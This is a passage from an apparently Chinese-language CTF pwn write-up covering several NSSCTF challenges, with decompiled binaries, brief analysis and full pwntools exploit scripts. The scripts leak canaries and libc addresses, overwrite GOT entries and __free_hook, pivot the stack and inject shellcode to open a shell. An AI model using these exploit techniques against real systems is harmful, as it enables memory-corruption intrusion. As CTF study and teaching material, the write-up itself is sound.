    sla(b"Her name is :",content)
def delete(idx):
    choice(2)
    sla(b"Index :",str(idx))
add(0x40,"aaa")
add(0x40,"aaa")
add(0x10,"aaa")
delete(0)
delete(1)
add(0x10,p64(elf.sym['backdoor']))
choice(3)
sla(b"Index :",str(0))

inter()
```

### [CISCN 2022 初赛]login_normal

```sh
[*] '/home/pwn/pwn/nssctf/11.11/CISCN_2022_初赛_login_normal/pwn'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
```

防御全开的一个题目

逆向一下

```c
unsigned __int64 __fastcall sub_FFD(const char *a1)
{
  char *sa; // [rsp+8h] [rbp-48h]
  char *sb; // [rsp+8h] [rbp-48h]
  char *sc; // [rsp+8h] [rbp-48h]
  char *sd; // [rsp+8h] [rbp-48h]
  char v7; // [rsp+17h] [rbp-39h]
  int v8; // [rsp+1Ch] [rbp-34h]
  int v9; // [rsp+2Ch] [rbp-24h]
  void *dest; // [rsp+30h] [rbp-20h]
  char *s1; // [rsp+38h] [rbp-18h]
  char *nptr; // [rsp+40h] [rbp-10h]
  unsigned __int64 v13; // [rsp+48h] [rbp-8h]

  v13 = __readfsqword(0x28u);
  memset(qword_202040, 0, sizeof(qword_202040));
  v8 = 0;
  v7 = 0;
  dest = 0LL;
  while ( !*a1 || *a1 != '\n' && (*a1 != '\r' || a1[1] != '\n') )
  {
    if ( v8 <= 5 )
      qword_202040[2 * v8] = a1;
    sb = strchr(a1, ':');
    if ( !sb )
    {
      puts("error.");
      exit(1);
    }
    *sb = 0;
    for ( sc = sb + 1; *sc && (*sc == ' ' || *sc == '\r' || *sc == '\n' || *sc == '\t'); ++sc )
      *sc = 0;
    if ( !*sc )
    {
      puts("abort.");
      exit(2);
    }
    if ( v8 <= 5 )
      qword_202040[2 * v8 + 1] = sc;
    sd = strchr(sc, 10);
    if ( !sd )
    {
      puts("error.");
      exit(3);
    }
    *sd = 0;
    a1 = sd + 1;
    if ( *a1 == 13 )
      *a1++ = 0;
    s1 = (char *)qword_202040[2 * v8];
    nptr = (char *)qword_202040[2 * v8 + 1];
    if ( !strcasecmp(s1, "opt") )
    {
      if ( v7 )
      {
        puts("error.");
        exit(5);
      }
      v7 = atoi(nptr);
    }
    else
    {
      if ( strcasecmp(s1, "msg") )
      {
        puts("error.");
        exit(4);
      }
      if ( strlen(nptr) <= 1 )
      {
        puts("error.");
        exit(5);
      }
      v9 = strlen(nptr) - 1;
      if ( dest )
      {
        puts("error.");
        exit(5);
      }
      dest = calloc(v9 + 8, 1uLL);
      if ( v9 <= 0 )
      {
        puts("error.");
        exit(5);
      }
      memcpy(dest, nptr, v9);
    }
    ++v8;
  }
  *a1 = 0;
  sa = (char *)(a1 + 1);
  if ( *sa == 10 )
    *sa = 0;
  switch ( v7 )
  {
    case 2:
      sub_DA8((const char *)dest);
      break;
    case 3:
      sub_EFE((const char *)dest);
      break;
    case 1:
      sub_CBD((const char *)dest);
      break;
    default:
      puts("error.");
      exit(6);
  }
  return __readfsqword(0x28u) ^ v13;
}
```

逆向出格式发现`v9 = strlen(nptr) - 1;`​所以我们又多一个字符无效字符

```c
unsigned __int64 __fastcall sub_DA8(const char *a1)
{
  unsigned int v1; // eax
  size_t v2; // rax
  int i; // [rsp+14h] [rbp-2Ch]
  void *dest; // [rsp+18h] [rbp-28h]
  unsigned __int64 v6; // [rsp+28h] [rbp-18h]

  v6 = __readfsqword(0x28u);
  for ( i = 0; i < strlen(a1); ++i )
  {
    if ( !isprint(a1[i]) && a1[i] != 10 )
    {
      puts("oh!");
      exit(-1);
    }
  }
  if ( unk_202028 != 1 )
  {
    puts("oh!");
    exit(-1);
  }
  if ( unk_202024 )
  {
    v1 = getpagesize();
    dest = (void *)(int)mmap((char *)&loc_FFE + 2, v1, 7, 34, 0, 0LL);
    v2 = strlen(a1);
    memcpy(dest, a1, v2);
    ((void (*)(void))dest)();
  }
  else
  {
    puts(a1);
  }
  return __readfsqword(0x28u) ^ v6;
}
```

发现往可执行的mmap里面写入shell

```python
from struct import pack
from ctypes import *
from LibcSearcher import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
    context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
    ip = "xxx"
    port = 1111
    p = remote(ip, port)
else:
    p = process('./pwn')
    info("pid: {}".format(p.pid))
elf = ELF("./pwn")
#libc = ELF('./libc-2.23-x64.so')
# clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
rop = ROP("./pwn")
ret = rop.find_gadget(['ret'])[0]
rdi = rop.find_gadget(['pop rdi','ret'])[0]
info("ret addr : {:#x}".format(ret))
info("rdi addr : {:#x}".format(rdi))

sl("opt:1\nmsg:ro0tt\n")
shellcode=b"RRYh00AAX1A0hA004X1A4hA00AX1A8QX44Pj0X40PZPjAX4znoNDnRYZnCXAA"
payload=b'opt:2\nmsg:'+shellcode+b'\n'
sl(payload)
inter()
```

### [BJDCTF 2020]babyrop2

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  init(argc, argv, envp);
  gift();
  vuln();
  return 0;
}
unsigned __int64 gift()
{
  char format[8]; // [rsp+0h] [rbp-10h] BYREF
  unsigned __int64 v2; // [rsp+8h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  puts("I'll give u some gift to help u!");
  __isoc99_scanf("%6s", format);
  printf(format);
  puts(byte_400A05);
  fflush(0LL);
  return __readfsqword(0x28u) ^ v2;
}
unsigned __int64 vuln()
{
  _BYTE buf[24]; // [rsp+0h] [rbp-20h] BYREF
  unsigned __int64 v2; // [rsp+18h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  puts("Pull up your sword and tell me u story!");
  read(0, buf, 0x64uLL);
  return __readfsqword(0x28u) ^ v2;
}
```

可以泄露canary的值

```sh
# pwn @ DESKTOP-D3OTKCS in ~/pwn/nssctf/11.11/BJDCTF_2020_babyrop2 [18:12:38] C:130             │   2         0x40090f main+53
$ python3 exp.py                                                                                │   3   0x7fa4fe4fdd90 __libc_start_call_main+128
[+] Starting local process './pwn': pid 7089                                                    │   4   0x7fa4fe4fde40 __libc_start_main+128
[*] pid: 7089                                                                                   │   5         0x4006c9 _start+41
[*] '/home/pwn/pwn/nssctf/11.11/BJDCTF_2020_babyrop2/pwn'                                       │────────────────────────────────────────────────────────────────────────────────────────────────
    Arch:       amd64-64-little                                                                 │pwndbg> search N1ght
    RELRO:      Partial RELRO                                                                   │Searching for byte: b'N1ght'
    Stack:      Canary found                                                                    │[heap]          0x142e2a0 0xa746867314e /* 'N1ght\n' */
    NX:         NX enabled                                                                      │[stack]         0x7fffc44857b0 0x746867314e /* 'N1ght' */
    PIE:        No PIE (0x400000)                                                               │[stack]         0x7fffc4487660 0x746867314e /* 'N1ght' */
    Stripped:   No                                                                              │[stack]         0x7fffc44878d0 0x746867314e /* 'N1ght' */
[*] Loaded 14 cached gadgets for './pwn'                                                        │pwndbg> stack
[*] ret addr : 0x4005f9                                                                         │00:0000│ rsp 0x7fffc44878b8 —▸ 0x4008c3 (vuln+60) ◂— nop
[*] rdi addr : 0x400993                                                                         │01:0008│ rsi 0x7fffc44878c0 —▸ 0x7fa4fe745040 (_rtld_global) —▸ 0x7fa4fe7462e0 ◂— 0
/home/pwn/pwn/nssctf/11.11/BJDCTF_2020_babyrop2/exp.py:7: BytesWarning: Text is not bytes; assum│02:0010│-018 0x7fffc44878c8 —▸ 0x400870 (gift+92) ◂— nop
ing ASCII, no guarantees. See https://docs.pwntools.com/#bytes                                  │03:0018│-010 0x7fffc44878d0 ◂— 0x746867314e /* 'N1ght' */
  def sl(a) : p.sendline(a)                                                                     │04:0020│-008 0x7fffc44878d8 ◂— 0xca0d406c4cf14500
[*] running in new terminal: ['/usr/bin/gdb', '-q', './pwn', '-p', '7089']                      │05:0028│ rbp 0x7fffc44878e0 —▸ 0x7fffc4487900 ◂— 1
[+] Waiting for debugger: Done                                                                  │06:0030│+008 0x7fffc44878e8 —▸ 0x40090f (main+53) ◂— mov eax, 0
[*] Paused (press any to continue)                                                              │07:0038│+010 0x7fffc44878f0 ◂— 0x1000
                                                                                                │pwndbg>
```

发现在下一个也就是%2加入5个寄存器就是canary值

大小足够泄露两个地址好找libc版本

```python
from struct import pack
from ctypes import *
from LibcSearcher import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
    context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
    ip = "node4.anna.nssctf.cn"
    port = 28119
    p = remote(ip, port)
else:
    p = process('./pwn')
    info("pid: {}".format(p.pid))
elf = ELF("./pwn")
#libc = ELF('./libc-2.23-x64.so')
# clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
rop = ROP("./pwn")
ret = rop.find_gadget(['ret'])[0]
rdi = rop.find_gadget(['pop rdi','ret'])[0]
info("ret addr : {:#x}".format(ret))
info("rdi addr : {:#x}".format(rdi))
p.recv()
sl("%7$p")
canary = int(rl("00")[-18:].decode("utf-8"),16)
info("canary: {:#x}".format(canary))
offset = 0x20 + 8
payload1 = flat([cyclic(offset-0x10),canary,0xdeaf,rdi,elf.got['puts'],elf.plt['puts']],rdi,elf.got['read'],elf.plt['puts'],elf.sym['vuln'])
sl(payload1)
puts_addr = get_addr()
read_addr = get_addr()
info("puts addr : {:#x}".format(puts_addr))
info("read addr : {:#x}".format(read_addr))
libc_base = puts_addr - 0x6f690
system = libc_base + 0x45390
bin_sh = libc_base + 0x18cd57
payload2 = flat([cyclic(offset-0x10),canary,0xdeaf,rdi,bin_sh,system])
sl(payload2)
inter()
```

### [SUCTF 2018 招新赛]basic pwn

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  char s[268]; // [rsp+10h] [rbp-110h] BYREF
  int v5; // [rsp+11Ch] [rbp-4h]

  scanf("%s", s);
  v5 = strlen(s);
  printf("Hi %s\n", s);
  return 0;
}
int callThisFun(void)
{
  char *path[4]; // [rsp+0h] [rbp-20h] BYREF

  path[0] = "/bin/cat";
  path[1] = "flag.txt";
  path[2] = 0LL;
  return execve("/bin/cat", path, 0LL);
}
```

很简单一个溢出

```python
from struct import pack
from ctypes import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
    context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
    ip = "xxx"
    port = 1111
    p = remote(ip, port)
else:
    p = process('./pwn')
    info("pid: {}".format(p.pid))
elf = ELF("./pwn")
#libc = ELF('./libc-2.23-x64.so')
# clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
rop = ROP("./pwn")
ret = rop.find_gadget(['ret'])[0]
rdi = rop.find_gadget(['pop rdi','ret'])[0]
info("ret addr : {:#x}".format(ret))
info("rdi addr : {:#x}".format(rdi))
offset = 0x110 + 8
payload1 = flat([cyclic(offset),0x401157])

sl(payload1)
inter()
```

### [HDCTF 2023]Minions

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  _BYTE buf[48]; // [rsp+0h] [rbp-30h] BYREF

  init(argc, argv, envp);
  vuln();
  puts("\nDo you have an invitation key?");
  if ( key == 102 )
  {
    puts("welcome,tell me more about you");
    read(0, buf, 0x40uLL);
    puts("That's great.Do you like Minions?");
    read(0, &hdctf, 0x28uLL);
  }
  else
  {
    puts("sorry,you can't in");
  }
  return 0;
}
```

key在bss段上`0x0000000006010A0`​

```c
int vuln()
{
  char buf[208]; // [rsp+0h] [rbp-D0h] BYREF

  puts("Welcome to HDCTF.What you name?\n");
  read(0, buf, 0xD0uLL);
  printf("Hello,");
  return printf(buf);
}
```

存在格式化字符串

可以打栈迁移，当前old_ebp保存了old_ebp的地址，我们可以泄露出来

```python
from struct import pack
from ctypes import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
    context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
    ip = "node5.anna.nssctf.cn"
    port = 22952
    p = remote(ip, port)
else:
    p = process('./pwn')
    info("pid: {}".format(p.pid))
elf = ELF("./pwn")
#libc = ELF('./libc-2.23-x64.so')
# clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
rop = ROP("./pwn")
ret = rop.find_gadget(['ret'])[0]
rdi = rop.find_gadget(['pop rdi','ret'])[0]
leave = rop.find_gadget(['leave','ret'])[0]
info("ret addr : {:#x}".format(ret))
info("rdi addr : {:#x}".format(rdi))
info("leave addr : {:#x}".format(leave))
key = 0x0000000006010A0
offset = 0x30 + 8
payload1 = fmtstr_payload(6,{key:102})
r()
sl(payload1)
r()
payload2 = flat([cyclic(offset),0x400610])
sl(payload2)
sl("%32$p")
rl("Hello,")
fake_ebp = int(p.recvuntil("\n\n",drop=True).decode("utf-8"),16) - 0x28
success("fake_ebp: {:#x}".format(fake_ebp))
bin_sh = fake_ebp - 8
success("fake_ebp: {:#x}".format(fake_ebp))
success("bin_sh: {:#x}".format(bin_sh))
payload3 = flat(["/bin/sh\x00",ret,rdi,bin_sh,elf.sym['system'],])
payload3 = payload3.ljust(offset-8,b'\x00') + p64(fake_ebp-8) + p64(leave)
sl(payload3)
inter()
```

格式化字符串

```python
from struct import pack
from ctypes import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
    context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
    ip = "node5.anna.nssctf.cn"
    port = 22952
    p = remote(ip, port)
else:
    p = process('./pwn')
    info("pid: {}".format(p.pid))
elf = ELF("./pwn")
#libc = ELF('./libc-2.23-x64.so')
# clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
rop = ROP("./pwn")
ret = rop.find_gadget(['ret'])[0]
rdi = rop.find_gadget(['pop rdi','ret'])[0]
leave = rop.find_gadget(['leave','ret'])[0]
info("ret addr : {:#x}".format(ret))
info("rdi addr : {:#x}".format(rdi))
info("leave addr : {:#x}".format(leave))

key = 0x0000000006010A0
offset = 0x30 + 8

payload1=fmtstr_payload(6,{0x6010A0:0x66})
payload2=cyclic(0x38)+p64(0x400610)
payload3=fmtstr_payload(6,{elf.got['printf']:elf.sym['system']})

sa('What you name?',payload1)
sa('more about you',payload2)
sa('Minions?','sa')
sa('What you name?',payload3)
sa('more about you',payload2)
sa('Minions?','sa')
sa('What you name?',"/bin/sh\x00")
inter()
```

## 11.12

### [HNCTF 2022 WEEK4]ezheap

首先更换一个glibc2.23的ld

```python
patchelf --set-interpreter /home/pwn/pwnenv/glibc-all-in-one/libs/2.23-0ubuntu11.3_amd64/ld-linux-x86-64.so.2 pwn
```

然后更换一下libc

```python
patchelf --replace-needed libc.so.6 ./libc-2.23.so pwn
```

主代码逻辑

```c
int __fastcall __noreturn main(int argc, const char **argv, const char **envp)
{
  int v3; // [rsp+Ch] [rbp-4h]

  init_env(argc, argv, envp);
  puts("Easy Note.");
  while ( 1 )
  {
    while ( 1 )
    {
      menu();
      v3 = getnum();
      if ( v3 != 4 )
        break;
      edit();
    }
    if ( v3 > 4 )
    {
LABEL_13:
      puts("Invalid!");
    }
    else if ( v3 == 3 )
    {
      show();
    }
    else
    {
      if ( v3 > 3 )
        goto LABEL_13;
      if ( v3 == 1 )
      {
        add();
      }
      else
      {
        if ( v3 != 2 )
          goto LABEL_13;
        delete();
      }
    }
  }
}
```

菜单

```c
int menu()
{
  puts("1.Add.");
  puts("2.Delete.");
  puts("3.Show.");
  puts("4.Edit.");
  return puts("Choice: ");
}
```

添加

```c
int add()
{
  __int64 v0; // rbx
  __int64 v1; // rax
  int v3; // [rsp+0h] [rbp-20h]
  int v4; // [rsp+4h] [rbp-1Ch]

  puts("Input your idx:");//输入id
  v3 = getnum();
  puts("Size:");//输入大小
  v4 = getnum();
  if ( (unsigned int)v4 > 0x100 )//不能大于0x100
  {
    LODWORD(v1) = puts("Invalid!");
  }
  else
  {
    heaplist[v3] = malloc(0x20uLL);//首先在heaplist[id]开辟一个0x20的空间
    if ( !heaplist[v3] )//当这个空间申请失败，报错
    {
      puts("Malloc Error!");
      exit(1);
    }
    v0 = heaplist[v3];
    *(_QWORD *)(v0 + 16) = malloc(v4);//在他的chunk的0x10位后，存入一个指针，指针指向开辟的一个chunk
    *(_QWORD *)(heaplist[v3] + 32LL) = &puts;//在他的0x20位后，存入一个puts函数的地址
    if ( !*(_QWORD *)(heaplist[v3] + 16LL) )//heap的0x10的chunk申请失败，报错
    {
      puts("Malloc Error!");
      exit(1);
    }
    sizelist[v3] = v4;//管理size大小的list
    puts("Name: ");
    if ( !(unsigned int)read(0, (void *)heaplist[v3], 0x10uLL) )//往chunk里面写入0x10的name
    {
      puts("Something error!");
      exit(1);
    }
    puts("Content:");
    if ( !(unsigned int)read(0, *(void **)(heaplist[v3] + 16LL), sizelist[v3]) )//往chunk里面存放的指针的chunk里面写入content内容
    {
      puts("Error!");
      exit(1);
    }
    puts("Done!");
    v1 = heaplist[v3];
    *(_DWORD *)(v1 + 24) = 1;//设置chunk的0x18为1
  }
  return v1;
}
```

删除

```c
_QWORD *delete()
{
  _QWORD *result; // rax
  unsigned int v1; // [rsp+Ch] [rbp-4h]

  puts("Input your idx:");
  v1 = getnum();//获取id
  if ( v1 <= 0x10 && *(_DWORD *)(heaplist[v1] + 24LL) )//id不能大于16和他的24位的值为1
  {
    free(*(void **)(heaplist[v1] + 16LL));//首先释放掉content
    free((void *)heaplist[v1]);//然后释放掉他自己
    sizelist[v1] = 0LL;//设置sizelist为空
    *(_DWORD *)(heaplist[v1] + 24LL) = 0;//设置使用位为0
    *(_QWORD *)(heaplist[v1] + 16LL) = 0LL;//设置指向的content chunk为0
    result = heaplist;//设置heaplist的id为空
    heaplist[v1] = 0LL;
  }
  else
  {
    puts("Error idx!");
    return 0LL;
  }
  return result;
}
```

查看

```c
__int64 show()
{
  int v1; // [rsp+Ch] [rbp-4h]

  puts("Input your idx:");
  v1 = getnum();//获取id
  if ( (unsigned int)v1 < 0x10 && heaplist[v1] )//不能大于16和不能为空
  {
    (*(void (__fastcall **)(_QWORD))(heaplist[v1] + 32LL))(heaplist[v1]);//puts(name)
    return (*(__int64 (__fastcall **)(_QWORD))(heaplist[v1] + 32LL))(*(_QWORD *)(heaplist[v1] + 16LL));//puts(content)
  }
  else
  {
    puts("Error idx!");
    return 0LL;
  }
}
```

修改

```c
ssize_t edit()
{
  unsigned int v1; // [rsp+8h] [rbp-8h]
  unsigned int nbytes; // [rsp+Ch] [rbp-4h]

  puts("Input your idx:");
  v1 = getnum();//获取id
  puts("Size:");
  nbytes = getnum();//获取size
  if ( v1 <= 0x10 && heaplist[v1] && nbytes <= 0x100 )
    return read(0, *(void **)(heaplist[v1] + 16LL), nbytes);//往chunk里面写入小于0x100字节的数据
  puts("Error idx!");
  return 0LL;
}
```

所以肯定存在堆溢出

puts遇到`\x00`​截断，我们知道

​

![image](./images/01.webp)

​

我们用edit溢出获取puts，将name指向puts的地址，然后修改free_hook为system，然后内容为`/bin/sh`​

```python
from struct import pack
from ctypes import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
    context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
    ip = "xxx"
    port = 1111
    p = remote(ip, port)
else:
    p = process('./pwn')
    info("pid: {}".format(p.pid))
elf = ELF("./pwn")
libc = ELF('./libc-2.23.so')
# clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
rop = ROP("./pwn")
ret = rop.find_gadget(['ret'])[0]
rdi = rop.find_gadget(['pop rdi','ret'])[0]
info("ret addr : {:#x}".format(ret))
info("rdi addr : {:#x}".format(rdi))

def add(idx,size,name,content):
    sla("Choice: ","1")
    sla("Input your idx:",str(idx))
    sla("Size:",str(size))
    sla("Name: ",name)
    sla("Content:",content)
def edit(idx,size,content):
    sla("Choice: ","4")
    sla("Input your idx:",str(idx))
    sla("Size:",str(size))
    s(content)
def show(idx):
    sla("Choice: ","3")
    sla("Input your idx:",str(idx))
def free(idx):
    sla("Choice: ","2")
    sla("Input your idx:",str(idx))

add(0,0x10,"N1ght","TestAAA")
add(1,0x10,"AAA","BBB")
edit(0,0x31,b"A"*0x18 + p64(0x31) + b"\x00"*0x10 + b'\x80')
show(1)
puts_addr = get_addr()
success("puts_addr: {:#x}".format(puts_addr))
# rl("AAAAAAAAAAAAAAAA")
# second_heap = u64(p.recvuntil("\n",drop=True).ljust(8,b'\x00'))
# success("second_heap: {:#x}".format(second_heap))
# edit(1,0x50,b"A"*0x18 + p64(0x31) + b"A"*0x28)
# show(2)
libc_base = puts_addr - libc.sym['puts']
free_hook = libc_base + libc.symbols["__free_hook"]
system = libc_base + libc.symbols["system"]
# debug()
edit(0,0x40,0x18*b'a'+p64(0x31)+b'a'*0x10+p64(free_hook))
edit(0,0x40,'/bin/sh\x00')
edit(1,0x40,p64(system))
free(0)
inter()
```

### [GDOUCTF 2023]Random

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  FILE *v3; // rdi
  __int64 v4; // rdx
  __int64 v5; // rcx
  __int64 v6; // r8
  __int64 v7; // r9
  unsigned int v8; // eax
  int v10; // [rsp+0h] [rbp-10h] BYREF
  int v11; // [rsp+4h] [rbp-Ch]
  int v12; // [rsp+8h] [rbp-8h]
  int i; // [rsp+Ch] [rbp-4h]

  setbuf(stdin, 0LL);
  setbuf(stdout, 0LL);
  v3 = stderr;
  setbuf(stderr, 0LL);
  v12 = 100;
  sandbox((__int64)v3, 0LL, v4, v5, v6, v7);
  v8 = time(0LL);
  srand(v8);
  for ( i = 0; i < v12; ++i )
  {
    v11 = rand() % 50;
    puts("please input a guess num:");
    if ( (unsigned int)__isoc99_scanf("%d", &v10) == -1 )
      exit(0);
    if ( getchar() != '\n' )
      exit(1);
    if ( v11 == v10 )
    {
      puts("good guys");
      vulnerable();
    }
    else
    {
      puts("no,no,no");
    }
  }
  return 0;
}
ssize_t vulnerable()
{
  _BYTE buf[32]; // [rsp+0h] [rbp-20h] BYREF

  puts("your door");
  return read(0, buf, 0x40uLL);
}
int __fastcall sandbox(__int64 a1, __int64 a2, __int64 a3, __int64 a4, __int64 a5, __int64 a6)
{
  __int64 v7; // [rsp+0h] [rbp-40h] BYREF
  __int16 v8; // [rsp+10h] [rbp-30h] BYREF
  char v9; // [rsp+12h] [rbp-2Eh]
  char v10; // [rsp+13h] [rbp-2Dh]
  int v11; // [rsp+14h] [rbp-2Ch]
  __int16 v12; // [rsp+18h] [rbp-28h]
  char v13; // [rsp+1Ah] [rbp-26h]
  char v14; // [rsp+1Bh] [rbp-25h]
  int v15; // [rsp+1Ch] [rbp-24h]
  __int16 v16; // [rsp+20h] [rbp-20h]
  char v17; // [rsp+22h] [rbp-1Eh]
  char v18; // [rsp+23h] [rbp-1Dh]
  int v19; // [rsp+24h] [rbp-1Ch]
  __int16 v20; // [rsp+28h] [rbp-18h]
  char v21; // [rsp+2Ah] [rbp-16h]
  char v22; // [rsp+2Bh] [rbp-15h]
  int v23; // [rsp+2Ch] [rbp-14h]
  __int16 v24; // [rsp+30h] [rbp-10h]
  char v25; // [rsp+32h] [rbp-Eh]
  char v26; // [rsp+33h] [rbp-Dh]
  int v27; // [rsp+34h] [rbp-Ch]
  __int16 v28; // [rsp+38h] [rbp-8h]
  char v29; // [rsp+3Ah] [rbp-6h]
  char v30; // [rsp+3Bh] [rbp-5h]
  int v31; // [rsp+3Ch] [rbp-4h]

  v8 = 32;
  v9 = 0;
  v10 = 0;
  v11 = 4;
  v12 = 21;
  v13 = 0;
  v14 = 2;
  v15 = -1073741762;
  v16 = 32;
  v17 = 0;
  v18 = 0;
  v19 = 0;
  v20 = 21;
  v21 = 0;
  v22 = 1;
  v23 = 59;
  v24 = 6;
  v25 = 0;
  v26 = 0;
  v27 = 0;
  v28 = 6;
  v29 = 0;
  v30 = 0;
  v31 = 2147418112;
  LOWORD(v7) = 6;
  prctl(38, 1LL, 0LL, 0LL, 0LL, a6, v7, &v8);
  return prctl(22, 2LL, &v7);
}
```

发现有sandbox使用seccomp-tools查看

​

![image](./images/02.png)

​

​

![image](./images/03.webp)

​

栈可执行

由于可控空间太小，栈可执行，修改rax和rdi为0，然后修改rdx为0x100，然后rsi添加0x100调用syscall。

由于read的时候rsi为栈中buf的值，所以我们call rsi即可返回buf里，然后执行`xor rax, rax; xor rdi, rdi; push 0x100; pop rdx; add rsi, 0x100; syscall; call rsi;`​读取一段汇编到rsi里面，然后调用rsi里的代码

​

![image](./images/04.webp)

​

```python
from struct import pack
from ctypes import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
